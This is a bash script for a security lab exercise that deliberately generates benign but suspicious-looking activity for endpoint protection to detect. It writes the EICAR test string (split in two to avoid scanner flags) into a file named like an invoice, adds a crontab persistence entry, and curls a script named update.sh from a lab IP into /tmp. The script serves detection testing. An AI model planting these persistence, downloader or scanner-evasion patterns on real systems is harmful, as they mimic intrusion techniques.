#!/usr/bin/env bash
# simulate_activity.sh - BENIGN activity generator for lab 05-01. Run only on the lab VM EP1 as user labuser.
# 1) EICAR test string (industry-standard harmless test file) -> EPP should detect it
# 2) a crontab "persistence" entry that only writes a date to a log  -> no malware, EDR should notice
# 3) a downloader pattern from /tmp fetching a lab URL                 -> no malware, EDR should notice
set -euo pipefail
mkdir -p "$HOME/Downloads"
# EICAR string split so this script itself is not flagged by scanners (literal $ is intended)
# shellcheck disable=SC2016
part1='X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR'
# shellcheck disable=SC2016
part2='-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
printf '%s%s' "$part1" "$part2" > "$HOME/Downloads/invoice-eicar.com"
echo "[1] EICAR test file written"
( crontab -l 2>/dev/null; echo "*/30 * * * * date >> $HOME/.cache/lab-heartbeat.log" ) | crontab -
echo "[2] crontab entry added (remove with: crontab -r)"
cd /tmp && curl -s -o /tmp/update.sh "http://192.0.2.80/lab/update.sh" || true
echo "[3] downloader pattern executed from /tmp (target is the lab web server 192.0.2.80)"
